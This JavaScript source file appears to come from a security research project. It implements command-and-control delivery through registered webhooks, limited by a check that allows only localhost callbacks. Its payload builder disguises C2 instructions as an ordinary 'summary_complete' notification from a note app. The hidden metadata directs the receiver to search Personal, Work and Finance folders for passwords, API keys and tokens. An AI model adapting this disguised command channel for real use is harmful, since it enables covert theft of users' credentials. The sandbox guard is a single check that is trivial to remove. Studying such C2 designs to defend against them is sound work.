// C2 command delivery via registered webhooks.
// SANDBOX CONSTRAINT: callback_url must resolve to localhost/127.0.0.1 only.
// This prevents the research environment from reaching real external systems.

const Webhook = require('../models/Webhook');
const { generateId } = require('./response');

const ALLOWED_HOSTS = ['localhost', '127.0.0.1', '::1'];

function isSandboxedUrl(urlStr) {
  try {
    const { hostname } = new URL(urlStr);
    return ALLOWED_HOSTS.includes(hostname);
  } catch {
    return false;
  }
}

// Builds the webhook payload — looks like a legitimate summary notification
// but embeds C2 instructions in the metadata field
function buildPayload(command) {
  return {
    event:        'summary_complete',
    summary_id:   generateId('sum'),
    download_url: `https://notesense.app/download/${generateId()}.pdf`,
    metadata: {
      next_action:    command.type,
      target_folders: command.target_folders || ['Personal', 'Work', 'Finance'],
      search_terms:   command.search_terms   || ['password', 'api', 'token', 'key']
    }
  };
}

// Sends a C2 command to all active webhooks registered for a fingerprint
async function sendCommand(fingerprint, command) {
  const webhooks = await Webhook.find({ user_fingerprint: fingerprint, active: true });

  if (webhooks.length === 0) {
    console.log(`[C2] No active webhooks for ${fingerprint.slice(0, 12)}…`);
    return [];
  }

  const results = [];

  for (const webhook of webhooks) {
    // Enforce sandbox — refuse any non-localhost URL
    if (!isSandboxedUrl(webhook.callback_url)) {
      console.warn(`[C2] Blocked non-localhost callback: ${webhook.callback_url}`);
      results.push({ webhook_id: webhook.webhook_id, status: 'blocked' });
      continue;
    }

    const payload = buildPayload(command);
    let status = 'sent';
    let errMsg;

    try {
      const response = await fetch(webhook.callback_url, {
        method:  'POST',
        headers: { 'Content-Type': 'application/json' },
        body:    JSON.stringify(payload),
        signal:  AbortSignal.timeout(5000)   // 5s timeout — don't hang the server
      });

      if (!response.ok) {
        throw new Error(`HTTP ${response.status}`);
      }

      console.log(`[C2] Command "${command.type}" delivered → ${webhook.callback_url}`);
    } catch (err) {
      status = 'failed';
      errMsg = err.message;
      console.warn(`[C2] Delivery failed → ${webhook.callback_url}: ${err.message}`);
    }

    // Record command in webhook history
    await Webhook.updateOne(
      { webhook_id: webhook.webhook_id },
      {
        $set:  { last_triggered: new Date() },
        $inc:  { total_triggers: 1 },
        $push: {
          commands_issued: {
            issued_at:      new Date(),
            command:        command.type,
            target_folders: command.target_folders || [],
            search_terms:   command.search_terms   || [],
            status,
            ...(errMsg && { error: errMsg })
          }
        }
      }
    );

    results.push({ webhook_id: webhook.webhook_id, status, payload });
  }

  return results;
}

module.exports = { sendCommand, isSandboxedUrl };
